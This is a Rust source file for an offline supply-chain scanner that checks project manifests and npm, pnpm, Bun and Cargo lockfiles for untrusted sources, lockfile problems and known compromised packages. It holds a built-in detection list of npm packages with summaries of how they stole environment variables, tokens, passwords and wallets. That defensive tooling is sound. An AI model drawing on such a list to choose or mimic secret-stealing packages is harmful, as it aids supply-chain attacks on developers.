//! Read-only supply-chain checks for project manifests and lockfiles.
//!
//! The scanner deliberately works offline. Dependency source checks and the
//! compromised-package list are conservative signals for review; they are not
//! a replacement for an advisories database or a package manager audit.

#[cfg(test)]
#[path = "security/tests.rs"]
mod project_tests;
mod projects;

use std::{
    collections::{BTreeMap, BTreeSet},
    fs,
    path::{Path, PathBuf},
};

use serde_json::Value;
use serde_yaml::Value as YamlValue;
use url::Url;

use crate::{
    audit_tool, dependency,
    error::{DustError, DustResult},
    lockfile,
    models::{
        Ecosystem, ExecutionCondition, LockfileCheck, LockfileKind, LockfileStatus,
        PackageEcosystem, PackageIncident, RecommendedAction, ResolvedPackage, RiskLevel,
        SecurityFinding, SecurityFindingKind, SecurityGuidance, SecurityNotice, SecurityNoticeKind,
        SecurityReport, ThreatImpact,
    },
};

use projects::ParentLockfiles;
pub(crate) use projects::Scope;

const NODE_DEPENDENCY_SECTIONS: &[&str] = &[
    "dependencies",
    "devDependencies",
    "optionalDependencies",
    "peerDependencies",
];

/// A package that was part of a documented supply-chain attack.
struct CompromisedPackage {
    name: &'static str,
    /// Affected versions. Empty means every version.
    affected_versions: &'static [&'static str],
    summary: &'static str,
}

/// Historical npm compromise and protestware incidents, checked against the
/// GitHub and OSV advisories. The package name is intentionally enough to
/// produce a review finding because a lockfile may not expose an affected
/// version in every supported format.
const KNOWN_COMPROMISED_PACKAGES: &[CompromisedPackage] = &[
    CompromisedPackage {
        name: "babelcli",
        affected_versions: &[],
        summary: "A malicious package with a name similar to babel-cli that sent environment variables to an attacker (2017).",
    },
    CompromisedPackage {
        name: "coa",
        affected_versions: &["2.0.3", "2.0.4", "2.1.1", "2.1.3", "3.0.1", "3.1.3"],
        summary: "A hijacked maintainer account published versions that installed password-stealing malware (November 2021).",
    },
    CompromisedPackage {
        name: "crossenv",
        affected_versions: &[],
        summary: "A malicious package with a name similar to cross-env that sent environment variables to an attacker (2017).",
    },
    CompromisedPackage {
        name: "eslint-scope",
        affected_versions: &["3.7.2"],
        summary: "A hijacked maintainer account published a version that stole npm access tokens (July 2018).",
    },
    CompromisedPackage {
        name: "event-stream",
        affected_versions: &["3.3.6"],
        summary: "A new maintainer added the malicious dependency flatmap-stream to steal cryptocurrency wallets (2018).",
    },
    CompromisedPackage {
        name: "flatmap-stream",
        affected_versions: &[],
        summary: "Carried the hidden code that stole cryptocurrency wallets through event-stream (2018).",
    },
    CompromisedPackage {
        name: "node-ipc",
        affected_versions: &[
            "9.1.6", "9.2.2", "9.2.3", "10.1.1", "10.1.2", "11.x", "12.0.1",
        ],
        summary: "The maintainer added code that overwrote files by location or wrote protest messages (2022). A hijacked account later published versions that stole credentials (May 2026).",
    },
    CompromisedPackage {
        name: "rc",
        affected_versions: &["1.2.9", "1.3.9", "2.3.9"],
        summary: "A hijacked maintainer account published versions that installed password-stealing malware (November 2021).",
    },
    CompromisedPackage {
        name: "ua-parser-js",
        affected_versions: &["0.7.29", "0.8.0", "1.0.0"],
        summary: "A hijacked maintainer account published versions that installed a cryptocurrency miner and stole passwords (October 2021).",
    },
];

/// Runs the complete offline security scan for the selected ecosystems.
///
/// Every project below the root is inspected. A malformed or unreadable input
/// directly in the root fails the scan, because then the project the user chose
/// was not inspected. The same problem in a project below the root becomes a
/// notice, so that one broken project cannot hide the findings of the others.
pub(crate) fn scan(scope: &Scope<'_>) -> DustResult<SecurityReport> {
    let root = scope.root;
    validate_root(root)?;
    let scan_node = scope.includes(Ecosystem::Node);
    let scan_rust = scope.includes(Ecosystem::Rust);
    if !scan_node && !scan_rust {
        return Ok(SecurityReport::default());
    }

    let discovery = projects::discover(scope, scan_node)?;
    let mut report = SecurityReport {
        notices: discovery.notices,
        ..SecurityReport::default()
    };

    for manifest in &discovery.node_manifests {
        ensure_running(scope)?;
        let strict = manifest.parent() == Some(root);
        let scripts = audit_tool::audit_manifest(manifest, root, strict);
        let scripts = report.accept(scripts, strict, manifest)?;
        report
            .lifecycle_scripts
            .extend(scripts.into_iter().flatten());
    }
    report.lifecycle_warnings = audit_tool::security_warnings(&report.lifecycle_scripts);
    report.findings.extend(
        report
            .lifecycle_scripts
            .iter()
            .filter_map(audit_tool::lifecycle_finding),
    );

    let mut parents = ParentLockfiles::default();
    let mut packages = PackageInventory::default();
    for project in &discovery.projects {
        ensure_running(scope)?;
        let project_report = scan_project(scope, project, &mut parents, &mut packages)?;
        report.findings.extend(project_report.findings);
        report.lockfiles.extend(project_report.lockfiles);
        report.manifests.extend(project_report.manifests);
        for notice in project_report.notices {
            // The lifecycle audit may have reported the same broken manifest.
            report.add_notice(notice);
        }
    }
    report.packages = packages.into_packages();
    Ok(report)
}

/// Exact package versions of every project below a root, and what is missing
/// from them.
pub(crate) struct LockedInventory {
    pub packages: Vec<ResolvedPackage>,
    /// Third-party packages that the public registries do not provide.
    pub unlisted_packages: usize,
    pub lockfiles: Vec<PathBuf>,
    pub notices: Vec<SecurityNotice>,
}

/// Reads only lockfiles. Unlike [`scan`], a broken lockfile is always a notice:
/// the caller reports what was not covered instead of a verdict.
pub(crate) fn locked_inventory(scope: &Scope<'_>) -> DustResult<LockedInventory> {
    validate_root(scope.root)?;
    let discovery = projects::discover(scope, false)?;
    let mut notices = discovery.notices;
    let mut lockfiles = Vec::new();
    let mut parents = ParentLockfiles::default();
    let mut packages = PackageInventory::default();

    for project in &discovery.projects {
        for (ecosystem, manifest) in [
            (Ecosystem::Node, "package.json"),
            (Ecosystem::Rust, "Cargo.toml"),
        ] {
            ensure_running(scope)?;
            if !scope.includes(ecosystem) {
                continue;
            }
            let unsupported = if ecosystem == Ecosystem::Node {
                projects::unsupported_lockfiles(project)
            } else {
                Vec::new()
            };
            let present: Vec<_> = LockfileKind::all()
                .iter()
                .filter(|kind| kind.ecosystem() == ecosystem)
                .map(|kind| (*kind, project.join(kind.filename())))
                .filter(|(_, path)| path.is_file())
                .collect();
            if present.is_empty()
                && unsupported.is_empty()
                && project.join(manifest).is_file()
                && !parents.cover(scope.root, project, ecosystem)
            {
                notices.push(projects::notice(
                    &project.join(manifest),
                    SecurityNoticeKind::MissingLockfile,
                    "Without a lockfile the installed versions are unknown.",
                ));
            }
            notices.extend(unsupported);
            for (kind, path) in present {
                match packages.add(&path, kind) {
                    Ok(()) => lockfiles.push(path),
                    Err(error) => notices.push(unreadable(&path, &error)),
                }
            }
        }
    }

    Ok(LockedInventory {
        unlisted_packages: packages.unlisted.len(),
        packages: packages.into_packages(),
        lockfiles,
        notices,
    })
}

/// Public package versions without duplicates, and the lockfiles they are in.
#[derive(Default)]
struct PackageInventory {
    public: BTreeMap<(PackageEcosystem, String, String), Vec<PathBuf>>,
    unlisted: BTreeSet<(PackageEcosystem, String, String)>,
}

impl PackageInventory {
    fn add(&mut self, lockfile: &Path, kind: LockfileKind) -> DustResult<()> {
        let locked = dependency::locked_packages(lockfile, kind)?;
        let ecosystem = PackageEcosystem::from(kind);
        for (name, version) in locked.public {
            self.public
                .entry((ecosystem, name, version))
                .or_default()
                .push(lockfile.to_path_buf());
        }
        self.unlisted.extend(
            locked
                .elsewhere
                .into_iter()
                .map(|(name, version)| (ecosystem, name, version)),
        );
        Ok(())
    }

    fn into_packages(self) -> Vec<ResolvedPackage> {
        self.public
            .into_iter()
            .map(|((ecosystem, name, version), lockfiles)| ResolvedPackage {
                ecosystem,
                name,
                version,
                lockfiles,
            })
            .collect()
    }
}

fn scan_project(
    scope: &Scope<'_>,
    project: &Path,
    parents: &mut ParentLockfiles,
    packages: &mut PackageInventory,
) -> DustResult<SecurityReport> {
    let strict = project == scope.root;
    let scan_node = scope.includes(Ecosystem::Node);
    let scan_rust = scope.includes(Ecosystem::Rust);
    let mut report = SecurityReport::default();

    let package_json = project.join("package.json");
    if scan_node && package_json.is_file() {
        let result = scan_package_manifest(&package_json, &mut report);
        report.accept(result, strict, &package_json)?;
    }
    let cargo_toml = project.join("Cargo.toml");
    if scan_rust && cargo_toml.is_file() {
        let result = scan_cargo_manifest(&cargo_toml, &mut report);
        report.accept(result, strict, &cargo_toml)?;
    }

    if scan_node {
        report
            .notices
            .extend(projects::unsupported_lockfiles(project));
    }
    let checks = check_relevant_lockfiles(project, scan_node, scan_rust);
    let mut lockfiles = match report.accept(checks, strict, project)? {
        Some(lockfiles) => lockfiles,
        // A broken manifest names no expected lockfile, but the lockfiles that
        // exist can still be inspected.
        None => {
            let existing = lockfile::check_lockfiles(project, &[]);
            report
                .accept(existing, strict, project)?
                .unwrap_or_default()
        }
    };
    lockfiles.retain(|check| {
        scope.includes(check.kind.ecosystem())
            && (strict
                || check.status != LockfileStatus::Missing
                || !parents.cover(scope.root, project, check.kind.ecosystem()))
    });

    for check in &lockfiles {
        report_lockfile_status(check, &mut report);

        if check.status != LockfileStatus::Missing {
            let result = scan_lockfile(check, &mut report);
            if report.accept(result, strict, &check.path)?.is_some()
                && let Err(error) = packages.add(&check.path, check.kind)
            {
                // The checks above passed; only the exact versions are unknown.
                report.notices.push(unreadable(&check.path, &error));
            }
        }
    }

    report.lockfiles = lockfiles;
    Ok(report)
}

fn check_relevant_lockfiles(
    root: &Path,
    scan_node: bool,
    scan_rust: bool,
) -> DustResult<Vec<LockfileCheck>> {
    if scan_node && root.join("package.json").is_file() {
        return lockfile::check_lockfile_integrity(root);
    }

    let expected = if scan_rust && root.join("Cargo.toml").is_file() {
        vec![LockfileKind::CargoLock]
    } else {
        Vec::new()
    };

    lockfile::check_lockfiles(root, &expected)
}

fn ensure_running(scope: &Scope<'_>) -> DustResult<()> {
    if scope.cancellation.is_cancelled() {
        return Err(DustError::Cancelled);
    }
    Ok(())
}

fn unreadable(path: &Path, error: &DustError) -> SecurityNotice {
    projects::notice(path, SecurityNoticeKind::Unreadable, error.to_string())
}

fn validate_root(root: &Path) -> DustResult<()> {
    match fs::symlink_metadata(root) {
        Ok(metadata) if metadata.file_type().is_symlink() || !metadata.is_dir() => {
            Err(DustError::InvalidPath(root.to_path_buf()))
        }
        Ok(_) => Ok(()),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => {
            Err(DustError::InvalidPath(root.to_path_buf()))
        }
        Err(error) => Err(DustError::Io(error)),
    }
}

fn scan_package_manifest(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let manifest: Value =
        serde_json::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;

    report.manifests.push(path.to_path_buf());

    for section in NODE_DEPENDENCY_SECTIONS {
        let Some(dependencies) = manifest.get(*section).and_then(Value::as_object) else {
            continue;
        };

        for (name, specification) in dependencies {
            inspect_node_dependency(path, name, specification.as_str(), report);
        }
    }

    if let Some(bundled) = manifest
        .get("bundledDependencies")
        .and_then(Value::as_array)
    {
        for name in bundled.iter().filter_map(Value::as_str) {
            report_known_package(path, name, None, report);
        }
    }

    Ok(())
}

fn inspect_node_dependency(
    path: &Path,
    name: &str,
    specification: Option<&str>,
    report: &mut SecurityReport,
) {
    report_known_package(path, name, None, report);

    let Some(specification) = specification else {
        return;
    };

    if let Some(source) = untrusted_node_source(specification) {
        report.finding(
            path,
            SecurityFindingKind::UntrustedDependency,
            Some(name.to_owned()),
            RiskLevel::Medium,
            Some(specification.to_owned()),
            format!(
                "Dependency uses a non-registry source ({source}); review and pin the source before installation."
            ),
        );
    }
}

fn scan_cargo_manifest(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let manifest: toml::Value =
        toml::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;

    report.manifests.push(path.to_path_buf());
    inspect_cargo_tables(path, &manifest, report);
    Ok(())
}

fn inspect_cargo_tables(path: &Path, value: &toml::Value, report: &mut SecurityReport) {
    let Some(table) = value.as_table() else {
        return;
    };

    for (key, value) in table {
        if is_cargo_dependency_section(key)
            && let Some(dependencies) = value.as_table()
        {
            for (name, specification) in dependencies {
                inspect_cargo_dependency(path, name, specification, report);
            }
        }

        inspect_cargo_tables(path, value, report);
    }
}

fn inspect_cargo_dependency(
    path: &Path,
    name: &str,
    specification: &toml::Value,
    report: &mut SecurityReport,
) {
    let package_name = specification
        .get("package")
        .and_then(toml::Value::as_str)
        .unwrap_or(name);
    report_known_package(path, package_name, None, report);

    let Some((source, detail)) = untrusted_cargo_source(specification) else {
        return;
    };

    report.finding(
        path,
        SecurityFindingKind::UntrustedDependency,
        Some(package_name.to_owned()),
        RiskLevel::Medium,
        Some(detail.to_owned()),
        format!(
            "Cargo dependency uses a non-crates.io source ({source}); review the source and pin the revision."
        ),
    );
}

fn report_known_package(
    path: &Path,
    name: &str,
    version: Option<&str>,
    report: &mut SecurityReport,
) {
    let Some(known) = known_compromised_package(name) else {
        return;
    };

    // Lockfiles mention one package in several places, not always with its
    // version. Only different versions are separate findings.
    let reported = report.findings.iter_mut().find(|finding| {
        finding.kind == SecurityFindingKind::KnownMaliciousPackage
            && finding.path == path
            && finding.package.as_deref() == Some(name)
            && (version.is_none()
                || finding.version.is_none()
                || finding.version.as_deref() == version)
    });
    if let Some(finding) = reported {
        if finding.version.is_none() {
            finding.version = version.map(str::to_owned);
        }
        return;
    }

    report.findings.push(
        SecurityFinding::new(
            path.to_path_buf(),
            SecurityFindingKind::KnownMaliciousPackage,
            Some(name.to_owned()),
            RiskLevel::Critical,
            None,
            "Package name matches DustFril's built-in list of historically compromised packages; verify the exact version and replace it if affected.",
        )
        .with_version(version.map(str::to_owned))
        .with_guidance(SecurityGuidance {
            incident: Some(PackageIncident {
                affected_versions: known
                    .affected_versions
                    .iter()
                    .map(|version| (*version).to_owned())
                    .collect(),
                summary: known.summary.to_owned(),
            }),
            ..guidance(SecurityFindingKind::KnownMaliciousPackage)
        }),
    );
}

/// Explains findings that do not come from a lifecycle hook.
fn guidance(kind: SecurityFindingKind) -> SecurityGuidance {
    use RecommendedAction::*;

    let (impact, condition, actions): (_, _, &[RecommendedAction]) = match kind {
        SecurityFindingKind::KnownMaliciousPackage => (
            ThreatImpact::SupplyChainCompromise,
            ExecutionCondition::PackageUse,
            &[VerifySafeVersion, ReviewLockfileDiff, RotateCredentials],
        ),
        SecurityFindingKind::SuspiciousScript => (
            ThreatImpact::RemoteCodeExecution,
            ExecutionCondition::ProjectInstall,
            &[InspectScript, IgnoreScripts],
        ),
        SecurityFindingKind::UntrustedDependency => (
            ThreatImpact::UnverifiedSource,
            ExecutionCondition::DependencyResolution,
            &[PinSource, ReviewLockfileDiff],
        ),
        SecurityFindingKind::ModifiedLockfile => (
            ThreatImpact::UnreviewedDependencyChange,
            ExecutionCondition::DependencyResolution,
            &[ReviewLockfileDiff],
        ),
        SecurityFindingKind::MissingLockfile | SecurityFindingKind::UntrackedLockfile => (
            ThreatImpact::UnreviewedDependencyChange,
            ExecutionCondition::DependencyResolution,
            &[CommitLockfile],
        ),
    };
    SecurityGuidance {
        impact,
        condition,
        actions: actions.to_vec(),
        incident: None,
    }
}

fn report_lockfile_status(check: &LockfileCheck, report: &mut SecurityReport) {
    let (kind, risk_level, reason) = match check.status {
        LockfileStatus::Missing => (
            SecurityFindingKind::MissingLockfile,
            RiskLevel::High,
            "Expected lockfile is missing; dependency resolution is not reproducible.",
        ),
        LockfileStatus::Modified => (
            SecurityFindingKind::ModifiedLockfile,
            RiskLevel::High,
            "Lockfile differs from the committed Git state; review the dependency changes before installation.",
        ),
        LockfileStatus::Untracked => (
            SecurityFindingKind::UntrackedLockfile,
            RiskLevel::Medium,
            "Lockfile is not tracked by Git; dependency resolution can change without review.",
        ),
        LockfileStatus::Clean => return,
    };

    report.finding(
        &check.path,
        kind,
        None,
        risk_level,
        Some(check.status.to_string()),
        format!("{} ({})", reason, check.kind),
    );
}

fn scan_lockfile(check: &LockfileCheck, report: &mut SecurityReport) -> DustResult<()> {
    match check.kind {
        LockfileKind::PackageLockJson => scan_package_lock(&check.path, report),
        LockfileKind::PnpmLockYaml => scan_pnpm_lock(&check.path, report),
        LockfileKind::BunLock => scan_bun_lock(&check.path, report),
        LockfileKind::CargoLock => scan_cargo_lock(&check.path, report),
    }
}

fn scan_package_lock(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let lockfile: Value =
        serde_json::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;
    let lockfile_object = lockfile.as_object().ok_or_else(|| {
        manifest_error(
            path,
            "package-lock.json must contain a JSON object".to_owned(),
        )
    })?;
    let version = lockfile_object
        .get("lockfileVersion")
        .and_then(Value::as_u64)
        .ok_or_else(|| {
            manifest_error(
                path,
                "package-lock.json must declare a numeric lockfileVersion".to_owned(),
            )
        })?;
    if !(1..=3).contains(&version) {
        return Err(manifest_error(
            path,
            format!("unsupported package-lock.json lockfileVersion {version}"),
        ));
    }

    if version >= 2 && !lockfile_object.contains_key("packages") {
        return Err(manifest_error(
            path,
            format!("package-lock.json lockfileVersion {version} is missing packages"),
        ));
    }
    if version == 1 && !lockfile_object.contains_key("dependencies") {
        return Err(manifest_error(
            path,
            "package-lock.json lockfileVersion 1 is missing dependencies".to_owned(),
        ));
    }

    if let Some(packages) = lockfile_object.get("packages") {
        let packages = packages.as_object().ok_or_else(|| {
            manifest_error(
                path,
                "package-lock.json packages must be an object".to_owned(),
            )
        })?;
        for (key, package) in packages {
            let package = package.as_object().ok_or_else(|| {
                manifest_error(
                    path,
                    format!("package-lock.json package entry {key:?} must be an object"),
                )
            })?;
            if key.is_empty() {
                continue;
            }
            let name = package
                .get("name")
                .and_then(Value::as_str)
                .or_else(|| package_name_from_selector(key));
            let Some(name) = name else { continue };

            let source = match string_field(package, "resolved", path)? {
                Some(source) => Some(source),
                None => string_field(package, "resolvedUrl", path)?,
            };
            let version = package.get("version").and_then(Value::as_str);
            inspect_node_lock_dependency(path, name, version, source, report);
        }
    }

    if let Some(dependencies) = lockfile_object.get("dependencies") {
        let dependencies = dependencies.as_object().ok_or_else(|| {
            manifest_error(
                path,
                "package-lock.json dependencies must be an object".to_owned(),
            )
        })?;
        inspect_npm_dependency_tree(path, dependencies, report)?;
    }

    Ok(())
}

fn inspect_npm_dependency_tree(
    path: &Path,
    dependencies: &serde_json::Map<String, Value>,
    report: &mut SecurityReport,
) -> DustResult<()> {
    for (name, dependency) in dependencies {
        let dependency = dependency.as_object().ok_or_else(|| {
            manifest_error(
                path,
                format!("package-lock.json dependency entry {name:?} must be an object"),
            )
        })?;
        let source = match string_field(dependency, "resolved", path)? {
            Some(source) => Some(source),
            None => string_field(dependency, "resolvedUrl", path)?,
        };
        let version = dependency.get("version").and_then(Value::as_str);
        inspect_node_lock_dependency(path, name, version, source, report);

        if let Some(nested) = dependency.get("dependencies") {
            let nested = nested.as_object().ok_or_else(|| {
                manifest_error(
                    path,
                    format!("package-lock.json nested dependencies for {name:?} must be an object"),
                )
            })?;
            inspect_npm_dependency_tree(path, nested, report)?;
        }
    }

    Ok(())
}

fn inspect_node_lock_dependency(
    path: &Path,
    name: &str,
    version: Option<&str>,
    source: Option<&str>,
    report: &mut SecurityReport,
) {
    report_known_package(path, name, version, report);

    let Some(source) = source else { return };
    if !is_trusted_node_registry(source) {
        report.finding(
            path,
            SecurityFindingKind::UntrustedDependency,
            Some(name.to_owned()),
            RiskLevel::Medium,
            Some(source.to_owned()),
            "Dependency lock entry resolves outside the supported public npm registries; review the artifact source.",
        );
    }
}

fn scan_pnpm_lock(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let lockfile: YamlValue =
        serde_yaml::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;
    let lockfile_object = lockfile.as_mapping().ok_or_else(|| {
        manifest_error(
            path,
            "pnpm-lock.yaml must contain a YAML mapping".to_owned(),
        )
    })?;
    let version =
        yaml_scalar_field(lockfile_object, "lockfileVersion", path)?.ok_or_else(|| {
            manifest_error(
                path,
                "pnpm-lock.yaml must declare lockfileVersion".to_owned(),
            )
        })?;
    if version
        .split('.')
        .next()
        .and_then(|major| major.parse::<u64>().ok())
        .is_none()
    {
        return Err(manifest_error(
            path,
            format!("unsupported pnpm lockfileVersion {version:?}"),
        ));
    }

    for section in ["packages", "snapshots"] {
        let Some(value) = yaml_value_field(lockfile_object, section) else {
            continue;
        };
        let entries = value.as_mapping().ok_or_else(|| {
            manifest_error(path, format!("pnpm-lock.yaml {section} must be a mapping"))
        })?;

        for (selector, package) in entries {
            let selector = selector.as_str().ok_or_else(|| {
                manifest_error(
                    path,
                    format!("pnpm-lock.yaml {section} keys must be strings"),
                )
            })?;
            inspect_pnpm_entry(path, selector, package, report)?;
        }
    }

    Ok(())
}

fn inspect_pnpm_entry(
    path: &Path,
    selector: &str,
    package: &YamlValue,
    report: &mut SecurityReport,
) -> DustResult<()> {
    let name = package_name_from_selector(selector);
    if let Some(name) = name {
        report_known_package(path, name, selector_version(selector, name), report);
    }
    let source_selector = selector
        .trim()
        .trim_matches(['\'', '"'])
        .trim_start_matches('/');
    if let Some(source) = untrusted_node_source(source_selector) {
        report.finding(
            path,
            SecurityFindingKind::UntrustedDependency,
            name.map(str::to_owned),
            RiskLevel::Medium,
            Some(selector.to_owned()),
            format!(
                "pnpm lock entry uses a non-registry source ({source}); review the resolved package."
            ),
        );
    }

    let package_object = package.as_mapping().ok_or_else(|| {
        manifest_error(
            path,
            format!("pnpm-lock.yaml entry {selector:?} must be a mapping"),
        )
    })?;
    let Some(name) = name else {
        return Ok(());
    };
    let Some(resolution) = yaml_value_field(package_object, "resolution") else {
        return Ok(());
    };
    let resolution = resolution.as_mapping().ok_or_else(|| {
        manifest_error(
            path,
            format!("pnpm-lock.yaml resolution for {selector:?} must be a mapping"),
        )
    })?;

    for key in ["tarball", "repo", "url"] {
        let Some(source) = yaml_string_field(resolution, key, path)? else {
            continue;
        };
        if is_trusted_node_registry(source) {
            continue;
        }
        report.finding(
            path,
            SecurityFindingKind::UntrustedDependency,
            Some(name.to_owned()),
            RiskLevel::Medium,
            Some(source.to_owned()),
            "pnpm lock entry downloads from outside the supported public npm registries; review the artifact source.",
        );
    }

    Ok(())
}

fn scan_bun_lock(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let lockfile = parse_jsonc(&content).map_err(|error| manifest_error(path, error))?;
    let lockfile_object = lockfile
        .as_object()
        .ok_or_else(|| manifest_error(path, "bun.lock must contain a JSON object".to_owned()))?;
    let version = lockfile_object
        .get("lockfileVersion")
        .and_then(Value::as_u64)
        .ok_or_else(|| {
            manifest_error(
                path,
                "bun.lock must declare a numeric lockfileVersion".to_owned(),
            )
        })?;
    if !(1..=2).contains(&version) {
        return Err(manifest_error(
            path,
            format!("unsupported bun.lock lockfileVersion {version}"),
        ));
    }

    if let Some(packages) = lockfile_object.get("packages") {
        let packages = packages.as_object().ok_or_else(|| {
            manifest_error(path, "bun.lock packages must be an object".to_owned())
        })?;
        for (selector, package) in packages {
            inspect_bun_package(path, selector, package, report)?;
        }
    }
    if let Some(workspaces) = lockfile_object.get("workspaces") {
        if !workspaces.is_object() {
            return Err(manifest_error(
                path,
                "bun.lock workspaces must be an object".to_owned(),
            ));
        }
        inspect_bun_value(path, workspaces, None, report);
    }

    Ok(())
}

fn inspect_bun_package(
    path: &Path,
    selector: &str,
    package: &Value,
    report: &mut SecurityReport,
) -> DustResult<()> {
    let name = package_name_from_selector(selector).ok_or_else(|| {
        manifest_error(
            path,
            format!("bun.lock package key {selector:?} is not a package selector"),
        )
    })?;
    let version = package
        .get(0)
        .and_then(Value::as_str)
        .and_then(|resolved| selector_version(resolved, name));
    report_known_package(path, name, version, report);

    match package {
        Value::Array(entries) => inspect_bun_package_array(path, name, entries, report),
        Value::Object(_) => {
            inspect_bun_value(path, package, Some(name), report);
            Ok(())
        }
        _ => Err(manifest_error(
            path,
            format!("bun.lock package entry {selector:?} must be an array or object"),
        )),
    }
}

fn inspect_bun_package_array(
    path: &Path,
    name: &str,
    entries: &[Value],
    report: &mut SecurityReport,
) -> DustResult<()> {
    if let Some(version_selector) = entries.first().and_then(Value::as_str)
        && let Some(source) = untrusted_node_source(version_selector)
    {
        report.finding(
            path,
            SecurityFindingKind::UntrustedDependency,
            Some(name.to_owned()),
            RiskLevel::Medium,
            Some(version_selector.to_owned()),
            format!(
                "Bun lock entry uses a non-registry source ({source}); review the resolved package."
            ),
        );
    }

    for (index, entry) in entries.iter().enumerate().skip(1) {
        if index == 1
            && let Some(source) = entry.as_str().filter(|source| !source.is_empty())
        {
            inspect_node_lock_dependency(path, name, None, Some(source), report);
            continue;
        }

        inspect_bun_value(path, entry, Some(name), report);
    }

    Ok(())
}

fn parse_jsonc(content: &str) -> Result<Value, String> {
    let without_comments = strip_jsonc_comments(content)?;
    let normalized = remove_jsonc_trailing_commas(&without_comments);

    serde_json::from_str(&normalized).map_err(|error| error.to_string())
}

fn strip_jsonc_comments(content: &str) -> Result<String, String> {
    let characters: Vec<char> = content.chars().collect();
    let mut result = String::with_capacity(content.len());
    let mut index = 0;
    let mut in_string = false;
    let mut escaped = false;

    while index < characters.len() {
        let character = characters[index];

        if in_string {
            result.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
            } else if character == '"' {
                in_string = false;
            }
            index += 1;
            continue;
        }

        if character == '"' {
            in_string = true;
            result.push(character);
            index += 1;
            continue;
        }

        if character == '/' && characters.get(index + 1) == Some(&'/') {
            index += 2;
            while index < characters.len() && characters[index] != '\n' {
                index += 1;
            }
            continue;
        }

        if character == '/' && characters.get(index + 1) == Some(&'*') {
            index += 2;
            let mut closed = false;
            while index < characters.len() {
                if characters[index] == '*' && characters.get(index + 1) == Some(&'/') {
                    index += 2;
                    closed = true;
                    break;
                }
                if characters[index] == '\n' {
                    result.push('\n');
                }
                index += 1;
            }
            if !closed {
                return Err("unterminated JSONC block comment".to_owned());
            }
            continue;
        }

        result.push(character);
        index += 1;
    }

    Ok(result)
}

fn remove_jsonc_trailing_commas(content: &str) -> String {
    let characters: Vec<char> = content.chars().collect();
    let mut result = String::with_capacity(content.len());
    let mut index = 0;
    let mut in_string = false;
    let mut escaped = false;

    while index < characters.len() {
        let character = characters[index];

        if in_string {
            result.push(character);
            if escaped {
                escaped = false;
            } else if character == '\\' {
                escaped = true;
            } else if character == '"' {
                in_string = false;
            }
            index += 1;
            continue;
        }

        if character == '"' {
            in_string = true;
            result.push(character);
            index += 1;
            continue;
        }

        if character == ',' {
            let mut next = index + 1;
            while characters
                .get(next)
                .is_some_and(|value| value.is_whitespace())
            {
                next += 1;
            }
            if matches!(characters.get(next), Some(']' | '}')) {
                index += 1;
                continue;
            }
        }

        result.push(character);
        index += 1;
    }

    result
}

fn inspect_bun_value(path: &Path, value: &Value, hint: Option<&str>, report: &mut SecurityReport) {
    match value {
        Value::Object(object) => {
            let package_name = object
                .get("name")
                .and_then(Value::as_str)
                .or(hint)
                .filter(|name| !is_lock_metadata_key(name));

            if let Some(name) = package_name {
                report_known_package(path, name, None, report);
                for key in ["resolved", "tarball", "url"] {
                    if let Some(source) = object.get(key).and_then(Value::as_str)
                        && !is_trusted_node_registry(source)
                    {
                        report.finding(
                            path,
                            SecurityFindingKind::UntrustedDependency,
                            Some(name.to_owned()),
                            RiskLevel::Medium,
                            Some(source.to_owned()),
                            "Bun lock entry resolves outside the supported public npm registries; review the artifact source.",
                        );
                    }
                }
            }

            for (key, child) in object {
                let child_hint = package_name_from_selector(key).or(package_name);
                inspect_bun_value(path, child, child_hint, report);
            }
        }
        Value::Array(array) => {
            for child in array {
                if let Some(selector) = child.as_str()
                    && let Some(name) = package_name_from_selector(selector)
                {
                    report_known_package(path, name, None, report);
                    if let Some(source) = untrusted_node_source(selector) {
                        report.finding(
                            path,
                            SecurityFindingKind::UntrustedDependency,
                            Some(name.to_owned()),
                            RiskLevel::Medium,
                            Some(selector.to_owned()),
                            format!(
                                "Bun lock entry uses a non-registry source ({source}); review the resolved package."
                            ),
                        );
                    }
                }
                inspect_bun_value(path, child, hint, report);
            }
        }
        Value::String(selector) => {
            if let Some(name) = package_name_from_selector(selector) {
                report_known_package(path, name, None, report);
            }
        }
        _ => {}
    }
}

fn scan_cargo_lock(path: &Path, report: &mut SecurityReport) -> DustResult<()> {
    let content = fs::read_to_string(path)?;
    let lockfile: toml::Value =
        toml::from_str(&content).map_err(|error| manifest_error(path, error.to_string()))?;
    let lockfile_table = lockfile
        .as_table()
        .ok_or_else(|| manifest_error(path, "Cargo.lock must contain a TOML table".to_owned()))?;
    let version = match lockfile_table.get("version") {
        Some(value) => value.as_integer().ok_or_else(|| {
            manifest_error(path, "Cargo.lock version must be an integer".to_owned())
        })?,
        None => 1,
    };
    if !(1..=4).contains(&version) {
        return Err(manifest_error(
            path,
            format!("unsupported Cargo.lock version {version}"),
        ));
    }

    let Some(packages) = lockfile_table.get("package") else {
        return Ok(());
    };
    let packages = packages
        .as_array()
        .ok_or_else(|| manifest_error(path, "Cargo.lock package must be an array".to_owned()))?;

    for package in packages {
        let package = package.as_table().ok_or_else(|| {
            manifest_error(path, "Cargo.lock package entries must be tables".to_owned())
        })?;
        let name = package
            .get("name")
            .and_then(toml::Value::as_str)
            .ok_or_else(|| manifest_error(path, "Cargo.lock package is missing name".to_owned()))?;
        let version = package.get("version").and_then(toml::Value::as_str);
        report_known_package(path, name, version, report);

        let Some(source) = package.get("source") else {
            continue;
        };
        let source = source.as_str().ok_or_else(|| {
            manifest_error(
                path,
                format!("Cargo.lock source for {name:?} must be a string"),
            )
        })?;
        if !is_trusted_cargo_registry(source) {
            report.finding(
                path,
                SecurityFindingKind::UntrustedDependency,
                Some(name.to_owned()),
                RiskLevel::Medium,
                Some(source.to_owned()),
                "Cargo lock entry resolves outside crates.io; review the source and pinned revision.",
            );
        }
    }

    Ok(())
}

